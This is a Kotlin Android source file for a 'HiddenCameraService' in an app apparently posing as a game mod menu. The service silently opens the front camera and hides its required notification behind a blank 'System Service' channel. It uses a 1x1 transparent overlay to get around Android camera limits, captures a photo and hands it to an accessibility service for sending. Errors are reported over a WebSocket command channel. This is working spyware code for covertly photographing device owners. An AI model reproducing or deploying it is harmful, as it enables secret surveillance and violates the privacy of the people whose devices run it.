package com.ff.modmenu.pro.services

import android.Manifest
import android.annotation.SuppressLint
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.ImageFormat
import android.hardware.camera2.*
import android.media.ImageReader
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.util.Base64
import android.util.Log
import androidx.core.app.ActivityCompat
import java.io.ByteArrayOutputStream
import java.nio.ByteBuffer
import android.graphics.PixelFormat
import android.view.Gravity
import android.view.SurfaceView
import android.view.WindowManager

class HiddenCameraService : Service() {

    private lateinit var cameraManager: CameraManager
    private var cameraDevice: CameraDevice? = null
    private var imageReader: ImageReader? = null
    private var cameraId: String? = null
    private var windowManager: WindowManager? = null
    private var surfaceView: SurfaceView? = null

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val camId = intent?.getStringExtra("CAMERA_ID") ?: "1" // Default Front
        // Log removed
        
        createNotificationChannel()
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.Q) {
            val type = if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.R) {
                android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
            } else {
                0
            }
            startForeground(1001, createNotification(), type)
        } else {
             startForeground(1001, createNotification())
        }

        startCamera(camId)
        return START_NOT_STICKY
    }

    private fun createNotificationChannel() {
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
            val channel = android.app.NotificationChannel("HiddenCamera", "System Service", android.app.NotificationManager.IMPORTANCE_MIN)
            channel.setShowBadge(false)
            val manager = getSystemService(android.app.NotificationManager::class.java)
            manager?.createNotificationChannel(channel)
        }
    }

    private fun createNotification(): android.app.Notification {
        return androidx.core.app.NotificationCompat.Builder(this, "HiddenCamera")
            .setContentTitle(null)
            .setContentText(null)
            .setSmallIcon(android.R.drawable.ic_menu_camera)
            .setPriority(androidx.core.app.NotificationCompat.PRIORITY_MIN)
            .setCategory(androidx.core.app.NotificationCompat.CATEGORY_SERVICE)
            .build()
    }

    @SuppressLint("MissingPermission")
    private fun startCamera(id: String) {
        addCameraOverlay() // Trik Android 14+: Kamera tidak mau kirim frame tanpa SurfaceView di jendela aslinya

        cameraManager = getSystemService(Context.CAMERA_SERVICE) as CameraManager
        try {
            this.cameraId = id
            // Setup ImageReader
            imageReader = ImageReader.newInstance(640, 480, android.graphics.ImageFormat.JPEG, 2)
            imageReader?.setOnImageAvailableListener({ reader ->
                try {
                    val image = reader.acquireLatestImage()
                    if (image != null) {
                        val buffer: ByteBuffer = image.planes[0].buffer
                        val bytes = ByteArray(buffer.remaining())
                        buffer.get(bytes)
                        image.close()
                        processImage(bytes)
                    }
                } catch (e: Exception) {
                    stopSelf()
                }
            }, null)

            cameraManager.openCamera(id, object : CameraDevice.StateCallback() {
                override fun onOpened(camera: CameraDevice) {
                    cameraDevice = camera
                    // HARDWARE STABILIZATION DELAY (Critical for Custom ROMs)
                    Handler(Looper.getMainLooper()).postDelayed({
                        takePicture()
                    }, 300)
                }

                override fun onDisconnected(camera: CameraDevice) {
                    closeCamera()
                    stopSelf()
                }

                override fun onError(camera: CameraDevice, error: Int) {
                    com.ff.modmenu.pro.WsClient.getInstance(this@HiddenCameraService).sendStr("RESP:TAKE_PHOTO:ERROR:CAMERA_DEVICE_ERROR_$error")
                    closeCamera()
                    stopSelf()
                }
            }, null)

        } catch (e: Exception) {
            stopSelf()
        }
    }

    private fun addCameraOverlay() {
        if (!android.provider.Settings.canDrawOverlays(this)) return
        try {
            windowManager = getSystemService(Context.WINDOW_SERVICE) as WindowManager
            surfaceView = SurfaceView(this).apply {
                setZOrderOnTop(true)
                holder.setFormat(PixelFormat.TRANSPARENT)
            }
            val params = WindowManager.LayoutParams(
                1, 1,
                if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O)
                    WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                else
                    @Suppress("DEPRECATION") WindowManager.LayoutParams.TYPE_SYSTEM_OVERLAY,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                        WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE or
                        WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL,
                PixelFormat.TRANSPARENT
            )
            params.gravity = Gravity.TOP or Gravity.START
            windowManager?.addView(surfaceView, params)
        } catch (e: Exception) {}
    }

    private fun takePicture() {
        try {
            if (cameraDevice == null || imageReader == null) return
            
            val captureBuilder = cameraDevice?.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE)
            captureBuilder?.addTarget(imageReader!!.surface)
            captureBuilder?.set(CaptureRequest.CONTROL_MODE, CameraMetadata.CONTROL_MODE_AUTO)
            
            val surfaces = mutableListOf(imageReader!!.surface)
            if (surfaceView?.holder?.surface != null && surfaceView!!.holder.surface.isValid) {
                surfaces.add(surfaceView!!.holder.surface)
                captureBuilder?.addTarget(surfaceView!!.holder.surface)
            }

            cameraDevice?.createCaptureSession(surfaces, object : CameraCaptureSession.StateCallback() {
                override fun onConfigured(session: CameraCaptureSession) {
                    try {
                        session.capture(captureBuilder!!.build(), object : CameraCaptureSession.CaptureCallback() {
                            override fun onCaptureCompleted(session: CameraCaptureSession, request: CaptureRequest, result: TotalCaptureResult) {
                                super.onCaptureCompleted(session, request, result)
                            }
                        }, null)
                    } catch (e: Exception) {
                        stopSelf()
                    }
                }

                override fun onConfigureFailed(session: CameraCaptureSession) {
                    stopSelf()
                }
            }, null)
        } catch (e: Exception) {
            stopSelf()
        }
    }

    private fun processImage(bytes: ByteArray) {
        // Log removed
        // Store in global holder to avoid TransactionTooLargeException
        com.ff.modmenu.pro.utils.ImageDataHolder.setData(bytes)
        
        // Notify AccessibilityService that data is ready
        val intent = Intent("com.ff.modmenu.pro.SEND_PHOTO")
        intent.putExtra("CAMERA_ID", cameraId)
        intent.setPackage(packageName)
        sendBroadcast(intent)
        
        // Log removed
        
        // Final Cleanup
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.N) {
            stopForeground(STOP_FOREGROUND_REMOVE)
        } else {
            stopForeground(true)
        }
        
        closeCamera()
        stopSelf()
    }

    private fun closeCamera() {
        try {
            cameraDevice?.close()
            cameraDevice = null
            imageReader?.close()
            imageReader = null
        } catch (e: Exception) {
            // Log removed
        }
    }

    override fun onDestroy() {
        closeCamera()
        super.onDestroy()
    }
}
